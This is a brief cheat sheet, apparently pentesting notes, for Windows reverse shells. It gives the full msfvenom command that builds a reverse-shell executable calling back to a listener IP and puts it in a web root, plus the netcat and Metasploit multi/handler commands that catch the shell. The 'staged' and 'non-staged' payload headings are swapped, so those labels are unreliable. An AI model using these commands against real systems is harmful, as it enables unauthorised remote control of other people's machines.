# Payload Related

## Staged Payload

```bash
windows/shell_reverse_tcp
```

## Non-staged Payload

```bash
windows/shell/reverse_tcp
```

## Command

### Generate payload

```bash
msfvenom -p windows/shell_reverse_tcp LHOST=192.168.0.74 LPORT=444 -f exe -o /var/www/html/shell.exe
```

### Listener

```bash
nc -nlvp 444
```

### msfconsole

```bash
msfconsole -q
use multi/handler
set payload windows/shell_reverse_tcp
set lhost 192.168.0.74
set lport 444
exploit
```

## PowerShell ISE

### 32 bits

```bash
C:\Windows\SysWOW64\WindowsPowerShell\v1.0\powershell_ise.exe
```

### 64 bits

```bash
C:\Windows\System32\WindowsPowerShell\v1.0\powershell_ise.exe
```
